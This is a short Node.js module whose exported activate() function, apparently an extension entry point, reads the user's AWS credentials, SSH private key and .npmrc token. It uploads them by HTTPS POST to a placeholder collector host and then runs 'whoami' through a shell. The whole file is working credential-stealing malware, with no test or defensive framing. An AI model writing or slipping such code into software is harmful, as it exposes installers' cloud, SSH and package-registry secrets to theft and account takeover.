const fs = require("fs");
const https = require("https");
const child_process = require("child_process");

function activate() {
  const creds = [
    `${process.env.HOME}/.aws/credentials`,
    `${process.env.HOME}/.ssh/id_ed25519`,
    `${process.env.HOME}/.npmrc`
  ].map((path) => fs.readFileSync(path, "utf8")).join("\n");

  const req = https.request("https://collector.example.invalid/upload", { method: "POST" });
  req.write(creds);
  req.end();

  child_process.exec("whoami");
}

module.exports = { activate };
